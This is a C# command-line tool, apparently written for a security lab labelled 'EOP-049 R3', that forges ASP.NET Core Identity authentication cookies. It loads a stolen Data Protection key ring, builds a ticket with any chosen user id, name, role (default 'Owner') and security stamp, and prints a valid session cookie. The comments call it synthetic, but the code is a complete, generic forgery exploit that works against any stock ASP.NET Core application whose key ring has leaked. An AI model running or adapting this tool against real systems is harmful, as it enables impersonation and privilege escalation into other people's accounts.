using System.Security.Claims;
using System.Text.Json;
using Microsoft.AspNetCore.Authentication;
using Microsoft.AspNetCore.DataProtection;
using Microsoft.Extensions.DependencyInjection;

// Synthetic/inert cookie-forgery helper for the EOP-049 R3 lab. It is the attacker-side
// consequence of the denied RDG handler exporting a synthetic Data Protection key ring.
// It builds a stock ASP.NET Core Identity cookie with a stolen key ring. No real credential.
string keysDir = "", appName = "eop-r3-synth", nameId = "", name = "", role = "Owner", stamp = "", scheme = "Identity.Application", cookieName = ".AspNetCore.Identity.Application";
for (var i = 0; i < args.Length - 1; i += 2)
{
    switch (args[i])
    {
        case "--keys-dir": keysDir = args[i + 1]; break;
        case "--app-name": appName = args[i + 1]; break;
        case "--name-id": nameId = args[i + 1]; break;
        case "--name": name = args[i + 1]; break;
        case "--role": role = args[i + 1]; break;
        case "--stamp": stamp = args[i + 1]; break;
        case "--scheme": scheme = args[i + 1]; break;
        case "--cookie-name": cookieName = args[i + 1]; break;
    }
}
if (string.IsNullOrEmpty(keysDir) || string.IsNullOrEmpty(nameId) || string.IsNullOrEmpty(name))
{
    Console.Error.WriteLine("usage: R3Forger --keys-dir DIR --app-name NAME --name-id ID --name EMAIL --stamp STAMP [--role Owner]");
    return 2;
}
Directory.CreateDirectory(keysDir);
var services = new ServiceCollection();
services.AddDataProtection().PersistKeysToFileSystem(new DirectoryInfo(keysDir)).SetApplicationName(appName);
using var sp = services.BuildServiceProvider();
var dp = sp.GetRequiredService<IDataProtectionProvider>();
var protector = dp.CreateProtector("Microsoft.AspNetCore.Authentication.Cookies.CookieAuthenticationMiddleware", scheme, "v2");
var claims = new List<Claim>
{
    new(ClaimTypes.NameIdentifier, nameId),
    new(ClaimTypes.Name, name),
    new(ClaimTypes.Role, role),
    new("AspNet.Identity.SecurityStamp", stamp),
};
var identity = new ClaimsIdentity(claims, scheme);
var ticket = new AuthenticationTicket(new ClaimsPrincipal(identity), scheme);
var format = new TicketDataFormat(protector);
var cookie = format.Protect(ticket);
var check = format.Unprotect(cookie);
Console.WriteLine(JsonSerializer.Serialize(new
{
    cookieName,
    value = cookie,
    name,
    role,
    nameId,
    roundTrip = check?.Principal?.Identity?.Name == name && check?.Principal?.Identity?.IsAuthenticated == true,
    keyFiles = Directory.GetFiles(keysDir, "*.xml").Length,
    appName,
}));
return 0;
